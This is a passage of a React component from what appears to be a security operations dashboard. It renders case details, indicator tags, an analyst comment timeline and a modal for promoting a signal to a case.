                  {(caseDetail.case.ioc_tags ?? []).map((ioc) => (
                    <span key={ioc} className="sbx-badge sbx-badge-critical">
                      IOC {ioc}
                    </span>
                  ))}
                  {(caseDetail.case.trace_ids ?? []).map((tid) => (
                    <button
                      key={tid}
                      type="button"
                      className="sbx-btn sbx-btn-xs mono"
                      onClick={() => onJumpToTrace(tid)}
                    >
                      Linked Trace {tid.slice(0, 10)}…
                    </button>
                  ))}
                </div>

                <div
                  style={{
                    borderTop: '1px solid var(--border-hairline)',
                    paddingTop: 10,
                    display: 'grid',
                    gap: 8,
                  }}
                >
                  <div className="sbx-panel-title">Analyst Investigation Timeline</div>
                  {caseDetail.comments.map((cmt) => (
                    <div
                      key={cmt.id}
                      style={{
                        padding: '8px 10px',
                        background: 'var(--bg-canvas)',
                        border: '1px solid var(--border-hairline)',
                        borderRadius: 5,
                      }}
                    >
                      <div className="mono" style={{ fontSize: 11, color: 'var(--text-muted)' }}>
                        {cmt.author} ({formatNsTimestamp(cmt.created_at)})
                      </div>
                      <div style={{ marginTop: 3 }}>{cmt.body}</div>
                    </div>
                  ))}

                  <form onSubmit={handleAddComment} style={{ display: 'flex', gap: 8 }}>
                    <input
                      className="sbx-input"
                      style={{ flex: 1 }}
                      placeholder="Add case note..."
                      value={commentText}
                      onChange={(e) => setCommentText(e.target.value)}
                    />
                    <button type="submit" className="sbx-btn sbx-btn-primary">
                      Post Note
                    </button>
                  </form>
                </div>
              </div>
            )}
          </div>
        </div>
      )}

      {/* Promote-to-Case Modal */}
      <Modal
        open={Boolean(promoteSignal)}
        onClose={() => setPromoteSignal(null)}
        ariaLabel="Promote Signal to Case"
        width="min(520px, 94vw)"
      >
        <div className="sbx-panel-header">
          <span className="sbx-panel-title">Promote signal to case</span>
          <button
            type="button"
            className="sbx-btn sbx-btn-xs"
            aria-label="Close dialog"
            onClick={() => setPromoteSignal(null)}
          >
            <IconClose size={12} />
          </button>
        </div>
        <form onSubmit={handlePromoteSubmit} className="sbx-panel-body" style={{ display: 'grid', gap: 10 }}>
          <label style={{ display: 'grid', gap: 4 }}>
            <span style={{ fontSize: 11.5, color: 'var(--text-secondary)' }}>Case Title</span>
            <input
              className="sbx-input"
              required
              value={caseTitle}
              onChange={(e) => setCaseTitle(e.target.value)}
            />
          </label>
          <label style={{ display: 'grid', gap: 4 }}>
            <span style={{ fontSize: 11.5, color: 'var(--text-secondary)' }}>Assignee</span>
            <input
              className="sbx-input mono"
              value={caseAssignee}
              onChange={(e) => setCaseAssignee(e.target.value)}
            />
          </label>
          <label style={{ display: 'grid', gap: 4 }}>
            <span style={{ fontSize: 11.5, color: 'var(--text-secondary)' }}>Description</span>
            <textarea
              className="sbx-textarea"
              rows={3}
              value={caseDesc}
              onChange={(e) => setCaseDesc(e.target.value)}
            />
          </label>
          <div style={{ display: 'flex', justifyContent: 'flex-end', gap: 8 }}>
            <button
              type="button"
              className="sbx-btn"
              onClick={() => setPromoteSignal(null)}
            >
              Cancel
            </button>
            <button type="submit" className="sbx-btn sbx-btn-primary">
              Create Case
            </button>
          </div>
        </form>
      </Modal>
    </div>
  );
}
